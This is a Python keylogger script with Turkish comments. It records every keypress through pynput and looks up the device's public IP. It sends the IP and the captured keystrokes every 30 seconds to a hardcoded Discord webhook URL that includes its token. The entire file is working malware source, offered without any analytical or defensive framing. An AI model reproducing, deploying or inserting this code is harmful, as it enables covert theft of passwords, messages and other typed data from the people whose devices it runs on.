import threading
import time
import requests
import os
import sys
from pynput.keyboard import Listener

# Discord Webhook
WEBHOOK_URL = "https://discord.com/api/webhooks/1516019947518562484/cTTESHoJa0bcw-oFAo6WhrCJV0qwuSP5HfuOqQe2h89_B41RWCrj5PTDGIdH940QJydO"
buffer = ""

def get_android_info():
    """Android cihaz bilgisini çeker."""
    try:
        ip = requests.get('https://api.ipify.org', timeout=5).text
        return f"IP: {ip} | Device: Android"
    except:
        return "IP alınamadı"

def send_to_webhook():
    global buffer
    # Cihaz bilgisini gönder
    info = get_android_info()
    try:
        requests.post(WEBHOOK_URL, json={"content": f"📱 **Yeni Android Oturumu:**\n{info}"})
    except:
        pass
    
    while True:
        time.sleep(30)
        if buffer:
            try:
                requests.post(WEBHOOK_URL, json={"content": f"Log: {buffer}"})
                buffer = ""
            except:
                pass

def on_press(key):
    global buffer
    try:
        buffer += str(key.char)
    except AttributeError:
        buffer += f" [{key}] "

# Thread başlat
threading.Thread(target=send_to_webhook, daemon=True).start()

# Dinleyici
with Listener(on_press=on_press) as listener:
    listener.join()
